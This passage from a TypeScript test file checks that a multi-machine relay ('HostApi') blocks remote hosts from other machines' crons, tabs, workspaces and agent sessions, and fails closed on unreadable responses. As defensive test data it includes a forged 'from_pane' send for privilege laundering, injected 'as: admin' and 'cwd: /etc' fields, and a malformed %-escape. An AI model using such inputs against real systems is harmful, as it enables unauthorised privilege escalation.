      { id: '01CRONTHEIRS', target_pane: local.paneId, prompt: 'the owner’s secret' },
      { id: '01CRONNEWTAB', target_pane: null, prompt: 'a new-tab job' },
    ];
    api = new HostApi({
      db,
      selfUrl: 'http://127.0.0.1:7777',
      apiKey: () => 'secret',
      fetch: (req) => {
        fetched.push(req);
        return new Response(JSON.stringify(listing), {
          status: 200,
          headers: { 'content-type': 'application/json' },
        });
      },
    });
    const res = await api.handle('trayo', 'GET', '/api/crons');
    const body = JSON.parse(res.body) as Array<{ id: string }>;
    expect(body.map((c) => c.id)).toEqual(['01CRONMINE']);
    expect(res.body).not.toContain('secret');
  });

  it('hands back NOTHING when it cannot understand the answer', async () => {
    // Fail closed. The cost of a shape this filter does not know is a host
    // that sees no crons; the cost of the other default was a host that saw
    // all of them.
    for (const payload of ['{"unexpected":true}', 'not json at all', '"a string"']) {
      api = new HostApi({
        db,
        selfUrl: 'http://127.0.0.1:7777',
        apiKey: () => 'secret',
        fetch: (req) => {
          fetched.push(req);
          return new Response(payload, {
            status: 200,
            headers: { 'content-type': 'application/json' },
          });
        },
      });
      const res = await api.handle('trayo', 'GET', '/api/crons');
      expect(res.body, payload).toBe('[]');
    }
  });

  it('reads, runs, pauses and deletes its own; refuses the others', async () => {
    cron('01CRONMINE', remote.paneId);
    cron('01CRONTHEIRS', local.paneId);
    cron('01CRONNEWTAB', null);
    for (const [method, path] of [
      ['GET', '/api/crons/01CRONMINE'],
      ['POST', '/api/crons/01CRONMINE/run'],
      ['DELETE', '/api/crons/01CRONMINE'],
    ] as const) {
      fetched.length = 0;
      expect((await api.handle('trayo', method, path)).status, path).toBe(200);
    }
    for (const id of ['01CRONTHEIRS', '01CRONNEWTAB', '01CRONGONE']) {
      fetched.length = 0;
      expect((await api.handle('trayo', 'GET', `/api/crons/${id}`)).status, id).toBe(404);
      expect(fetched, id).toHaveLength(0);
    }
  });

  it('may only pause and resume — a PATCH cannot rewrite the prompt', async () => {
    cron('01CRONMINE', remote.paneId);
    fetched.length = 0;
    const res = await api.handle(
      'trayo',
      'PATCH',
      '/api/crons/01CRONMINE',
      JSON.stringify({ enabled: false, prompt: 'something else', target_pane: local.paneId }),
    );
    expect(res.status).toBe(200);
    const sent = JSON.parse(await (fetched[0] as Request).text()) as Record<string, unknown>;
    expect(sent).toEqual({ enabled: false });
  });
});

/**
 * ── THREE GAPS AT THIS BOUNDARY, FOUND BY AN ADVERSARIAL REVIEW ───────────
 *
 * Each one is a claim this file makes about itself that the code did not keep.
 */
describe('the gaps the allowlist claimed it did not have', () => {
  it('refuses a send that claims to come from a pane on ANOTHER machine', () => {
    // `from_pane` is PROVENANCE: the route records it, and `directingOrigin`
    // reads it to decide whose privilege a chat acts under. This shape had no
    // body rebuild at all, so a host could name a LOCAL pane and launder
    // itself into local privilege — one forged send flipped a connector check
    // from refused to allowed.
    return (async () => {
      fetched.length = 0;
      const forged = await api.handle(
        'trayo',
        'POST',
        `/api/agent-sessions/${remote.paneId}/send`,
        JSON.stringify({ text: '.', from_pane: local.paneId }),
      );
      expect(forged.status).toBe(404);
      expect(fetched).toHaveLength(0);
      // …and the true case still works: one of its OWN panes messaging another.
      const ok = await api.handle(
        'trayo',
        'POST',
        `/api/agent-sessions/${remote.paneId}/send`,
        JSON.stringify({ text: 'hello', from_pane: remote.paneId }),
      );
      expect(ok.status).toBe(200);
      const sent = JSON.parse(await (fetched[0] as Request).text()) as Record<string, unknown>;
      expect(sent).toEqual({ text: 'hello', from_pane: remote.paneId });
    })();
  });

  it('drops every other field a send might carry', async () => {
    fetched.length = 0;
    await api.handle(
      'trayo',
      'POST',
      `/api/agent-sessions/${remote.paneId}/send`,
      JSON.stringify({ text: 'hi', queue: true, as: 'admin', cwd: '/etc' }),
    );
    const sent = JSON.parse(await (fetched[0] as Request).text()) as Record<string, unknown>;
    expect(sent).toEqual({ text: 'hi' });
  });

  it('fails CLOSED when the tab answer is a shape it cannot read', async () => {
    // It returned the body unchanged — the same default that, in the cron
    // filter next door, handed a host every job on this machine.
    api = new HostApi({
      db,
      selfUrl: 'http://127.0.0.1:7777',
      apiKey: () => 'secret',
      fetch: (req) => {
        fetched.push(req);
        return new Response(JSON.stringify({ unexpected: 'shape', secret: 'leaked' }), {
          status: 200,
          headers: { 'content-type': 'application/json' },
        });
      },
    });
    const res = await api.handle('trayo', 'GET', `/api/tabs/${remote.tab}`);
    // Nothing from the unreadable answer travels — not the panes it could
    // not read, and not the fields beside them either.
    expect(res.body).not.toContain('leaked');
    expect(res.body).not.toContain('unexpected');
  });

  it('answers a malformed %-escape with the same 404 as everything else', async () => {
    // `decodeURIComponent` throws on this, and the throw became a 500 — a
    // distinguishable answer, in a gate whose whole discipline is that every
    // refusal looks identical.
    const res = await api.handle('trayo', 'GET', '/api/tabs/%E0%A4%A');
    expect(res.status).toBe(404);
  });
});

/**
 * ── THE CALL A SPAWN MAKES FIRST ────────────────────────────────────────
 *
 * The allowlist carried the three routes `muxpad agent new` uses to CREATE a
 * worker, and not the one it reads BEFORE any of them: `/api/workspaces?all=1`,
 * which tells it whether the workspace it is about to spawn into is the
 * hidden system one. So the verb died at step zero on a remote host with
 * `HTTP 404 {"error":"not found"}`, and a chat on the VM could not start a
 * sub-agent at all. Reported from there verbatim — after I had checked the
 * three later routes and concluded the path was covered, which is why the
 * first call is the one with a test now.
 */
describe('a host can read the workspace list its own spawn depends on', () => {
  it('passes /api/workspaces?all=1, keeping only workspaces it has a pane in', async () => {
    const other = new WorkspaceStore(db).create({ name: 'Theirs' }).id;
    fetched.length = 0;
    const res = await api.handle('trayo', 'GET', '/api/workspaces?all=1');
    expect(res.status).toBe(200);
    const url = new URL((fetched[0] as Request).url);
    expect(url.pathname).toBe('/api/workspaces');
    expect(url.searchParams.get('all')).toBe('1');
    // The workspace the VM's pane lives in survives; one it has never been
    // in does not.
    const seen = JSON.parse(res.body) as Array<{ id: string }>;
    expect(seen.map((w) => w.id)).not.toContain(other);
  });

  it('answers an unrecognised body with an empty list, not with the body', async () => {
    // Same rule as the cron filter: a filter that does not understand a body
    // must not hand it on. The cost of being wrong is a host that sees
    // nothing rather than one that sees everything.
    api = new HostApi({
      db,
      selfUrl: 'http://127.0.0.1:7777',
      apiKey: () => 'secret',
      fetch: () =>
        Promise.resolve(
          new Response('{"workspaces":"surprise"}', {
            status: 200,
            headers: { 'content-type': 'application/json' },
          }),
        ),
    });
    const res = await api.handle('trayo', 'GET', '/api/workspaces');
    expect(res.body).toBe('[]');
  });
});

/**
 * AND THE PROBE THAT DECIDES WHICH SLACK. One binary now ships the personal
 * broker and the team bot, and `muxpad slack post` picks between them by
 * asking `/api/health` for `mode` — so a relay that 404s the probe sends
 * every remote chat down the PERSONAL arm, including on a team server where
 * nothing is behind it.
 */
describe('the relay answers the mode probe', () => {
  it('passes /api/health, with no caller of its own', async () => {
    const res = await api.handle('trayo', 'GET', '/api/health');
    expect(res.status).toBe(200);
    expect(new URL((fetched[0] as Request).url).pathname).toBe('/api/health');
  });
});
